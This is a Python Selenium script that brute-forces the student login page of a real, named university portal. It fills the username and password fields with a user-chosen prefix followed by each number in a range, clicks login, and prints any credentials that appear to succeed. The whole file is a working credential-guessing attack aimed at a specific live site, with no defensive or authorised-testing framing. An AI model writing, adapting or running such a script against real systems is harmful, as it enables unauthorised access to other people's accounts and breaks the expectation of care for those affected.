from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.service import Service
from selenium.webdriver.chrome.options import Options
from webdriver_manager.chrome import ChromeDriverManager
import time

def brute_force(username, prefix, start, end):
    # Chrome options
    chrome_options = Options()
    chrome_options.add_argument("--start-maximized")
    chrome_options.add_argument("--disable-notifications")
    
    driver = webdriver.Chrome(service=Service(ChromeDriverManager().install()), options=chrome_options)
    driver.get("https://sms.iul.ac.in/Student/login.aspx")
    
    last_success = None
    
    for num in range(start, end + 1):
        password = f"{prefix}{str(num).zfill(len(str(end)))}"
        print(f"Trying password: {password}")
        
        # Input fields
        driver.find_element(By.ID, "txtun").clear()
        driver.find_element(By.ID, "txtun").send_keys(username)
        
        driver.find_element(By.ID, "txtpass").clear()
        driver.find_element(By.ID, "txtpass").send_keys(password)
        
        # Click login
        driver.find_element(By.ID, "btnlog").click()
        time.sleep(2)  # wait for response
        
        # Check for success (adjust condition based on actual login success indicator)
        if "Welcome" in driver.page_source or "Dashboard" in driver.page_source:
            last_success = password
            print(f"[+] SUCCESS: {username}:{password}")
    
    driver.quit()
    
    if last_success:
        print(f"\n[FINAL SUCCESS] {username}:{last_success}")
    else:
        print("\nNo successful login found.")

if __name__ == "__main__":
    username = input("Enter username: ")
    prefix = input("Enter password prefix: ")
    start = int(input("Enter starting number of range: "))
    end = int(input("Enter ending number of range: "))
    
    brute_force(username, prefix, start, end)

